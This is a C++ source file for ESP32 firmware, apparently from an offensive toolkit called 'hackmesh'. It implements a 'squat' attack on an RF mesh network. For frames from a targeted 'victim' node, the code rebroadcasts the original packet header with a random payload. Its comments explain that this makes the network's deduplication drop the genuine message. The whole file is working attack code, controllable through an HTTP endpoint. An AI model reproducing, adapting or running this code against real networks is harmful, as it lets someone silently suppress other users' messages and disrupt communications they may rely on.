#include "squat.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>
#include <time.h>

#include <pb_decode.h>

#include "api.h"
#include "control.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"

namespace hm {

static Squat *s_inst = nullptr;

void Squat::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;
  bus.subscribe([this](const Frame &f) { onFrame(f); });
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("squat: stopped by CONTROL/END");
    }
  });
  api.post("/api/tools/squat", [](Req &req, Res &res) {
    controlPostBody(CMD_SQUAT, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void Squat::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_Squat cmd = hackmesh_Squat_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_Squat_fields, &cmd)) {
    logf("squat: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("squat: stop");
    return;
  }
  victim_ = cmd.victim;
  dmsOnly_ = cmd.dms_only;
  active_ = true;
  logf("squat: start victim=%s%s", victim_ ? "filtered" : "all", dmsOnly_ ? " dms-only" : "");
}

void Squat::onFrame(const Frame &f) {
  if (!active_ || !bus_ || f.kind != Frame::RF || f.dir != Frame::RX || !f.payload || f.len < 16) return;
  uint32_t from;
  memcpy(&from, f.payload + 4, 4);
  if (victim_ && from != victim_) return;
  uint32_t to;
  memcpy(&to, f.payload, 4);
  if (dmsOnly_ && to == 0xFFFFFFFFu) return;

  // Re-send verbatim header (same dedup key AND same hop fields, so the
  // real packet can't escape via the hop_limit-upgrade path) with a garbage
  // payload of the same size. No encryption — dedup is pre-decrypt.
  uint8_t pkt[16 + 256];
  size_t n = f.len > sizeof(pkt) ? sizeof(pkt) : f.len;
  memcpy(pkt, f.payload, 16);                       // header verbatim
  esp_fill_random(pkt + 16, n - 16);                // garbage payload
  Frame out;
  out.kind = Frame::RF;
  out.dir = Frame::TX;
  out.timestampMs = millis();
  out.payload = pkt;
  out.len = n;
  bus_->publish(out);
  static uint32_t n_ = 0;
  if ((++n_ & 0x1f) == 1) logf("squat: %u packets squatted", (unsigned)n_);
}

bool squatRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
